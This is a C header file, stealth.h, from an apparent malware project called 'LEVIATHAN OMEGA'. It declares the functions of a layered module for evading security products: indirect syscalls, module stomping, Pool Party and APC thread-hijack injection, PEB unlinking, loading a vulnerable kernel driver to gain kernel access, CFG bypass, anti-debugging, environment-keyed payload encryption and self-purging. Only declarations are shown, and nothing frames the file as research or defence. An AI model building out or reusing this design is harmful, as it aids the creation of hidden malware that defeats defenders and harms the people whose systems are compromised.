// LEVIATHAN OMEGA — stealth.h
#ifndef STEALTH_H
#define STEALTH_H

#include "leviathan.h"

/* ============================================================================
 *  5GEN STEALTH MODULE — see stealth/stealth_5gen_plan.h for the full plan
 *  Layers: L1 syscall surface | L2 code origin | L3 memory visibility
 *          L4 callback/notify | L5 timing/sched | L6 env keying | L7 self-defense
 * ========================================================================== */

/* legacy 1st-gen init (kept for fallback only) */
void lv_stealth_init(void);

/* 5th-gen init — wires all modules in the order listed in the plan */
void lv_stealth5_init(void);

/* ---- L1 SYSCALL SURFACE ------------------------------------------------- */
void* lv_stealth5_indirect_syscall(const char* ntapi_name);   /* indirect_syscalls.c     */
void* lv_stealth5_relocate_ntdll(void);                       /* ntdll_relocate.c        */
void* lv_stealth5_resolve_clean(const char* name);            /* ntdll_relocate.c        */
void  lv_stealth5_apiset_register(void* our_ntdll);           /* apiset_abuse.c          */

/* ---- L2 CODE ORIGIN ----------------------------------------------------- */
void* lv_stealth5_module_stomp(void* payload,size_t plen);    /* module_stomp.c          */
void  lv_stealth5_callback_stomp(void* target);               /* callback_stomp.c        */
void  lv_stealth5_pool_party(void(*fn)(void*),void* ctx);     /* pool_party_inject.c     */
void  lv_stealth5_timer_sleep(u8* payload,size_t len,u32 ms); /* timer_stealth.c         */
void  lv_stealth5_thread_hijack(DWORD tid,void(*fn)(void*),void* ctx); /* thread_hijack_apc.c */
void  lv_stealth5_header_strip(void* base);                   /* header_strip.c          */
void  lv_stealth5_self_unmap(void* new_home,void(*p)(void*),void* ctx); /* self_unmap.c     */

/* ---- L3 MEMORY VISIBILITY ----------------------------------------------- */
void  lv_stealth5_peb_unlink(const char* name);               /* peb_unlink.c            */
void  lv_stealth5_vad_split(u8* buf,size_t len);              /* vad_split.c             */
void  lv_stealth5_working_set_purge(u32 interval_ms);         /* working_set_purge.c     */

/* ---- L4 CALLBACK & NOTIFY ----------------------------------------------- */
void  lv_stealth5_hw_bp_set(DWORD tid,void* addr,u8 dr_index,void(*h)(void*,CONTEXT*)); /* hw_breakpoint_hook.c */
void  lv_stealth5_ob_register(u64 kread,u64 kwrite);          /* ob_register_callback.c  */
void  lv_stealth5_ldr_lock_acquire(void);                     /* ldr_lock.c              */
void  lv_stealth5_ldr_lock_release(void);                     /* ldr_lock.c              */

/* ---- L5 TIMING & SCHEDULING --------------------------------------------- */
u32   lv_stealth5_circadian_next(void);                       /* circadian_jitter.c      */
void  lv_stealth5_lullaby_arm(u32 poll_ms);                   /* lullaby_trigger.c       */
LONG  lv_stealth5_lullaby_is_asleep(void);                    /* lullaby_trigger.c       */

/* ---- L6 ENVIRONMENT KEYING (no SHA, no Tor) ----------------------------- */
void  lv_stealth5_env_key(u8 key32[32]);                      /* env_key_chacha.c        */
void  lv_stealth5_chacha20(const u8 key32[32],const u8 nonce12[12],u8* buf,size_t len); /* env_key_chacha.c */
void  lv_stealth5_rdtsc_calibrate(void);                      /* rdtsc_lockstep.c        */
int   lv_stealth5_rdtsc_check(void);                          /* rdtsc_lockstep.c        */

/* ---- L7 SELF-DEFENSE ---------------------------------------------------- */
void  lv_stealth5_anti_debug_ti(void);                        /* anti_debug_ti.c         */
u64   lv_stealth5_byovd_load(void);                           /* byovd_kernel.c          */
void  lv_stealth5_byovd_unload(void);                         /* byovd_kernel.c          */
void  lv_stealth5_cfg_legalize(void* page,size_t len);        /* cfg_bypass.c            */
void  lv_stealth5_eh_arm(void* payload,void* ctx);            /* eh_frame_abuse.c        */
void  lv_stealth5_eh_trigger(void);                           /* eh_frame_abuse.c        */
void  lv_stealth5_purge_register(u8* p,size_t n);             /* self_purge_cold.c       */
void  lv_stealth5_purge_cold(void);                           /* self_purge_cold.c       */

#endif // STEALTH_H
